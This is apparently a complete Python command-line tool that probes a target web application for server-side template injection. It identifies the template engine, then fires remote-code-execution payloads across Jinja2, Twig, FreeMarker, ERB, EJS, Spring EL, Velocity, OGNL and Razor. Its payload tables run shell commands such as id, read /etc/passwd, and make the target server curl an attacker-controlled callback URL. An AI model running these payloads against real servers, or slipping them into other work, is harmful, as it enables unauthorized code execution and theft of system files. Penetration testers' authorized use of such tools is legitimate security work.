#!/usr/bin/env python3
import argparse
import json
import re
import secrets
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

PROBES = [
    ("double-braces", "{{{a}*{b}}}", "product", "Jinja2, Twig, Smarty, Pebble, Tornado", ["jinja2", "twig", "smarty"]),
    ("jinja-string-multiply", "{{{a}*'{b}'}}", "product", "Jinja2 or Smarty", ["jinja2"]),
    ("twig-string-repeat", "{{{a}*'{b}'}}", "repeat", "Twig", ["twig"]),
    ("dollar-braces", "${{{a}*{b}}}", "product", "FreeMarker, Thymeleaf, Spring EL, Mako", ["freemarker", "thymeleaf", "spel", "mako"]),
    ("erb-ejs", "<%= {a}*{b} %>", "product", "ERB, EJS", ["erb", "ejs"]),
    ("ruby-hash", "#{{{a}*{b}}}", "product", "Ruby string interpolation, JSF", ["erb"]),
    ("razor", "@({a}*{b})", "product", "Razor", ["razor"]),
    ("single-braces", "{{a}*{b}}", "product", "Smarty, Python f-string or format", ["smarty", "python-format"]),
    ("velocity", "#set($x={a}*{b})${x}", "product", "Velocity", ["velocity"]),
    ("ognl", "%{{{a}*{b}}}", "product", "OGNL (Struts)", ["ognl"]),
    ("freemarker-assign", "<#assign x={a}*{b}>${x}", "product", "FreeMarker", ["freemarker"]),
    ("thymeleaf-inline", "[[${{{a}*{b}}}]]", "product", "Thymeleaf inline expression", ["thymeleaf"]),
    ("jinja-attr", "{{''.__class__}}", "<class 'str'>", "Jinja2 (attribute access)", ["jinja2"]),
    ("jinja-lipsum", "{{lipsum}}", "<function", "Jinja2 (globals accessible)", ["jinja2"]),
]
EXEC = {
    "jinja2": [("cycler-popen", "{{cycler.__init__.__globals__.os.popen('echo {m}').read()}}"),
               ("lipsum-popen", "{{lipsum.__globals__['os'].popen('echo {m}').read()}}"),
               ("config-popen", "{{config.__class__.__init__.__globals__['os'].popen('echo {m}').read()}}"),
               ("cycler-id", "{{cycler.__init__.__globals__.os.popen('id').read()}}"),
               ("cycler-callback", "{{cycler.__init__.__globals__.os.popen('curl -s -m 4 {cb}').read()}}")],
    "python-format": [("format-popen", "{__import__('os').popen('echo {m}').read()}"),
                      ("format-callback", "{__import__('os').popen('curl -s -m 4 {cb}').read()}")],
    "mako": [("mako-popen", "${__import__('os').popen('echo {m}').read()}")],
    "twig": [("map-system", "{{['echo {m}']|map('system')}}"),
             ("filter-exec", "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('echo {m}')}}"),
             ("map-callback", "{{['curl -s -m 4 {cb}']|map('system')}}")],
    "freemarker": [("execute-new", "<#assign ex='freemarker.template.utility.Execute'?new()>${ex('echo {m}')}"),
                   ("execute-callback", "<#assign ex='freemarker.template.utility.Execute'?new()>${ex('curl -s -m 4 {cb}')}")],
    "smarty": [("system-func", "{system('echo {m}')}"), ("filter-system", "{'echo {m}'|system}")],
    "erb": [("erb-system", "<%= system('echo {m}') %>"), ("erb-backtick", "<%= `echo {m}` %>"),
            ("erb-callback", "<%= `curl -s -m 4 {cb}` %>"), ("erb-read", "<%= File.read('/etc/passwd') %>")],
    "ejs": [("ejs-execjs", "<%= process.mainModule.require('child_process').execSync('echo {m}') %>"),
            ("ejs-global", "<%= global.process.mainModule.require('child_process').execSync('id') %>"),
            ("ejs-callback", "<%= process.mainModule.require('child_process').execSync('curl -s -m 4 {cb}') %>")],
    "thymeleaf": [("thymeleaf-exec", "${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('echo {m}').getInputStream())}")],
    "spel": [("spel-ioutils", "${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('echo {m}').getInputStream())}"),
             ("spel-exec", "${T(java.lang.Runtime).getRuntime().exec('curl -s -m 4 {cb}')}")],
    "razor": [("razor-read", "@System.IO.File.ReadAllText('/etc/passwd')"),
              ("razor-process", "@(System.Diagnostics.Process.Start('cmd','/c echo {m}'))")],
    "velocity": [("velocity-exec", "#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))#set($ex=$rt.getRuntime().exec('echo {m}'))$ex.waitFor()"
                                  "#set($is=$ex.getInputStream())#set($cr=$x.class.forName('java.lang.Character'))#set($st=$x.class.forName('java.lang.String'))"
                                  "#foreach($i in [1..1000])#set($b=$is.read())#if($b==-1)#break#end#set($c=$cr.toChars($b))$st.valueOf($c)#end")],
    "ognl": [("ognl-exec", "%{#rt=@java.lang.Runtime@getRuntime(),#rt.exec('curl -s -m 4 {cb}')}")],
}
ERROR_HINTS = [(re.compile(pattern, re.I), engine) for pattern, engine in [
    (r"jinja2\.exceptions|JinjaError|TemplateSyntaxError", "Jinja2"), (r"Twig_Error|Twig\\Error|Twig_Sandbox_SecurityError", "Twig"),
    (r"freemarker\.core|FreeMarker template error", "FreeMarker"), (r"org\.thymeleaf|Thymeleaf", "Thymeleaf"),
    (r"org\.apache\.velocity|VelocityException", "Velocity"), (r"org\.springframework\.expression|SpelEvaluation", "Spring EL"),
    (r"ognl\.|OgnlException", "OGNL"), (r"javax\.el\.|jakarta\.el\.|ELException", "Java EL"), (r"Smarty Compiler|SmartyException", "Smarty"),
    (r"ActionView::Template::Error|SyntaxError in #__", "Ruby ERB"), (r"ReferenceError|is not defined", "JavaScript"),
    (r"Microsoft\.CSharp\.RuntimeBinder|Roslyn|Razor", "Razor"), (r"NameError|AttributeError", "Python")]]
ID_OUTPUT = re.compile(r"uid=\d+\([^\n)]{1,64}\)\s+gid=\d+|root:x:0:0")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def context(verify):
    ctx = ssl.create_default_context()
    if not verify:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    return ctx


def send(method, url, headers, body, timeout, verify):
    opener = urllib.request.build_opener(NoRedirect, urllib.request.HTTPSHandler(context=context(verify)))
    request = urllib.request.Request(url, data=body if method != "GET" else None, headers=dict(headers), method=method)
    try:
        with opener.open(request, timeout=timeout) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as error:
        return error.code, error.read()
    except (urllib.error.URLError, TimeoutError, OSError) as error:
        return 0, str(error).encode()


def read_request(path):
    with open(path, encoding="utf-8", errors="replace", newline="") as handle:
        raw = handle.read().replace("\r\n", "\n")
    head, _, body = raw.partition("\n\n")
    lines = head.split("\n")
    method, target = lines[0].split(" ")[:2]
    headers = []
    for line in lines[1:]:
        if ":" in line:
            name, value = line.split(":", 1)
            headers.append((name.strip(), value.strip()))
    host = next((value for name, value in headers if name.lower() == "host"), "")
    scheme = "https" if target.startswith("https://") or host.endswith(":443") else "http"
    url = target if target.startswith("http") else "%s://%s%s" % (scheme, host, target)
    return method.upper(), url, headers, body.rstrip("\n").encode()


def param_request(url, name, method, data, value):
    quoted = urllib.parse.quote_plus(value)
    if method == "GET":
        parts = urllib.parse.urlsplit(url)
        pairs = [pair for pair in parts.query.split("&") if pair and not pair.startswith(name + "=")]
        pairs.append("%s=%s" % (name, quoted))
        return method, urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, "&".join(pairs), "")), [], b""
    pairs = [pair for pair in (data or "").split("&") if pair and not pair.startswith(name + "=")]
    pairs.append("%s=%s" % (name, quoted))
    return method, url, [("Content-Type", "application/x-www-form-urlencoded")], "&".join(pairs).encode()


def fill(method, url, headers, body, payload):
    encoded = urllib.parse.quote(payload, safe="")
    url = url.replace("{payload}", encoded).replace("{payload_form}", urllib.parse.quote_plus(payload))
    headers = [(name, value.replace("{payload}", encoded)) for name, value in headers]
    text = body.decode("utf-8", errors="replace")
    text = text.replace("{payload}", payload).replace("{payload_form}", urllib.parse.quote_plus(payload))
    return method, url, headers, text.replace("{payload_json}", json.dumps(payload)[1:-1]).encode()


def error_hints(text):
    found = []
    for pattern, engine in ERROR_HINTS:
        if pattern.search(text):
            found.append(engine)
    return found


parser = argparse.ArgumentParser(description="Detect server-side template injection with arithmetic probes that survive reflection, name the engine from the "
                                             "syntax that evaluated and confirm code execution with engine-specific payloads.")
source = parser.add_mutually_exclusive_group(required=True)
source.add_argument("--request-file", help="raw request; {payload} marks the injection point ({payload} is URL-encoded in the path and raw in the body, "
                                           "{payload_form} form-encodes, {payload_json} escapes for JSON)")
source.add_argument("--url", help="target URL used with --param")
parser.add_argument("--param", help="query or form parameter replaced with the payload")
parser.add_argument("--method", default="GET", choices=["GET", "POST"])
parser.add_argument("--data", help="form body for POST with --url")
parser.add_argument("--prefix", default="", help="text placed before every payload")
parser.add_argument("--suffix", default="", help="text placed after every payload")
parser.add_argument("--detect-only", action="store_true", help="skip the execution payloads")
parser.add_argument("--exec", default="", help="run the execution payloads of these engine families regardless of detection (comma separated)")
parser.add_argument("--callback", help="URL of a listener you watch; adds payloads that make the server fetch URL/tti-<family>-<name>")
parser.add_argument("--verify", action="store_true", help="enforce TLS certificate checks")
parser.add_argument("--timeout", type=float, default=15)
parser.add_argument("--delay", type=float, default=0.2, help="seconds between requests")
parser.add_argument("--json", action="store_true", help="print the report as JSON")
args = parser.parse_args()

if args.request_file:
    method, url, headers, body = read_request(args.request_file)
    build = lambda payload: fill(method, url, headers, body, args.prefix + payload + args.suffix)
else:
    if not args.param:
        print("ssti_probe: --url needs --param")
        sys.exit(2)
    build = lambda payload: param_request(args.url, args.param, args.method, args.data, args.prefix + payload + args.suffix)
    url = args.url
nonce = secrets.token_hex(5)
marker = "SSTI" + nonce

report = {"target": url, "marker": marker, "probes": [], "executions": [], "engines": [], "findings": []}
base_status, base_text = send(*build(""), timeout=args.timeout, verify=args.verify)
base_lower = base_text.decode("utf-8", errors="replace")
if not base_text:
    print("ssti_probe: the baseline request failed: %s" % base_status)
    sys.exit(2)


def attempt(payload):
    time.sleep(args.delay)
    status, text = send(*build(payload), timeout=args.timeout, verify=args.verify)
    return status, text, text.decode("utf-8", errors="replace")


def evaluate(name, template, kind, engines, families, a, b):
    payload = template.replace("{a}", str(a)).replace("{b}", str(b))
    status, text, decoded = attempt(payload)
    wanted = str(a * b) if kind == "product" else str(b) * a if kind == "repeat" else kind
    hit = wanted in decoded and wanted not in base_lower
    entry = {"probe": name, "payload": payload, "status": status, "reflected": payload in decoded,
             "error_hints": error_hints(decoded) if status != base_status or status >= 500 else []}
    if hit and kind != "literal":
        status2, _, decoded2 = attempt(template.replace("{a}", "13").replace("{b}", "17"))
        wanted2 = str(13 * 17) if kind == "product" else "17" * 13
        hit = status2 == status and wanted2 in decoded2 and wanted2 not in base_lower
    entry["evaluated"] = bool(hit)
    if hit:
        entry["result"] = wanted
        entry["engines"] = engines
        for family in families:
            if family not in report["engines"]:
                report["engines"].append(family)
        report["findings"].append("%s: expression evaluated (%s produced %s): template injection, engine family %s" % (name, payload, wanted, engines))
    report["probes"].append(entry)
    return hit


for name, template, kind, engines, families in PROBES:
    evaluate(name, template, kind, engines, families, 7, 7)

if not args.detect_only:
    families = list(report["engines"])
    for family in [item for item in args.exec.split(",") if item]:
        if family not in families:
            families.append(family)
    for family in families:
        for name, template in EXEC.get(family, []):
            if "{cb}" in template and not args.callback:
                continue
            callback = "%s/tti-%s-%s-%s" % (args.callback.rstrip("/"), family, name, nonce) if args.callback else ""
            payload = args.prefix + template.replace("{m}", marker).replace("{cb}", callback) + args.suffix
            status, text, decoded = attempt(payload)
            executed = (marker in decoded and marker not in base_lower) or bool(ID_OUTPUT.search(decoded) and not ID_OUTPUT.search(base_lower))
            quote_variant = False
            if not executed and "'" in payload and "'" not in decoded and status == base_status:
                payload = payload.replace("'", '"')
                status, text, decoded = attempt(payload)
                quote_variant = True
                executed = (marker in decoded and marker not in base_lower) or bool(ID_OUTPUT.search(decoded) and not ID_OUTPUT.search(base_lower))
            entry = {"family": family, "name": name, "payload": payload, "status": status, "executed": executed, "quote_variant": quote_variant,
                     "error_hints": error_hints(decoded) if status != base_status or status >= 500 else [], "callback_sent": bool(callback)}
            report["executions"].append(entry)
            if executed:
                report["findings"].append("%s/%s: template code executed (marker or command output in the response)" % (family, name))
            elif entry["error_hints"]:
                report["findings"].append("%s/%s: engine error %s (the template is parsed, adjust the payload)" % (family, name, entry["error_hints"]))
if not report["findings"]:
    report["findings"].append("no expression evaluated with %d probes" % len(report["probes"]))

if args.json:
    print(json.dumps(report, indent=2))
else:
    print("template injection probe: %s (baseline %s)" % (url, base_status))
    for entry in report["probes"]:
        verdict = "EVALUATED" if entry["evaluated"] else "reflected only" if entry["reflected"] else "error " + "/".join(entry["error_hints"]) if entry["error_hints"] else "no change"
        print("  %-22s %s %-24s %s" % (entry["probe"], entry["status"], verdict, entry.get("engines", "")))
    for entry in report["executions"]:
        print("  %-12s %-18s %s %s%s%s" % (entry["family"], entry["name"], entry["status"], "EXECUTED" if entry["executed"] else "no effect",
                                           " (engine error: " + "/".join(entry["error_hints"]) + ")" if entry["error_hints"] else "",
                                           " double quotes" if entry["quote_variant"] else ""))
    print("engine candidates: %s" % (", ".join(report["engines"]) or "none"))
    print("findings:")
    for finding in report["findings"]:
        print("  - %s" % finding)
